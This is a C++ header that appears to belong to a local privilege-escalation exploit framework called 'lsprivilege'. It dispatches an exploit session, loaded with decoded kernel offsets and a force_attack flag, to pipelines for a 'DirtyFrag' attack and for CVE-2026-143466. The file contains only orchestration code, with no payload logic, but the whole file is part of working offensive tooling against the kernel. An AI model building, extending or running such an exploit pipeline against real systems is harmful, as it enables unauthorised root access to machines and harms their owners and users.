#ifndef LSPRIVILEGE_ORCHESTRATOR_HPP
#define LSPRIVILEGE_ORCHESTRATOR_HPP

#include "route/component_catalog.hpp"
#include "route/pipeline.hpp"
#include "route/route_policy.hpp"
#include "session/backend/cve_2026_143466_backend.hpp"
#include "session/backend/dirty_frag_backend.hpp"
#include "session/direct_frontend.hpp"
#include "session/exploit_session.hpp"

namespace lsprivilege::runtime {
    [[nodiscard]] inline RunResult run_orchestrated_pipeline(
        session::ExploitSession &exploit_session, const ComponentSelection &selection,
        const profile::kernel_offsets &decoded, const char *debug_dir, bool force_attack) {
        exploit_session.active_offsets = &decoded;
        switch (dispatch_target(selection)) {
            case DispatchTarget::Direct_DirtyFrag: {
                using P = Pipeline<session::frontend::DirectPolicy,
                                   session::backend::DirtyFragPolicy,
                                   route::DirtyFragPolicy>;
                static_assert(P::target == DispatchTarget::Direct_DirtyFrag,
                              "dispatch case must match the pipeline's target");
                return P::run(exploit_session, decoded, debug_dir, force_attack);
            }
            case DispatchTarget::Direct_Cve2026_143466: {
                using P = Pipeline<session::frontend::DirectPolicy,
                                   session::backend::Cve2026_143466Policy,
                                   route::Cve2026_143466Policy>;
                static_assert(P::target == DispatchTarget::Direct_Cve2026_143466,
                              "dispatch case must match the pipeline's target");
                return P::run(exploit_session, decoded, debug_dir, force_attack);
            }
            case DispatchTarget::None:
                return RunResult{.code = RunCode::Rejected};
        }
        return RunResult{.code = RunCode::Rejected};
    }
} // namespace lsprivilege::runtime

#endif
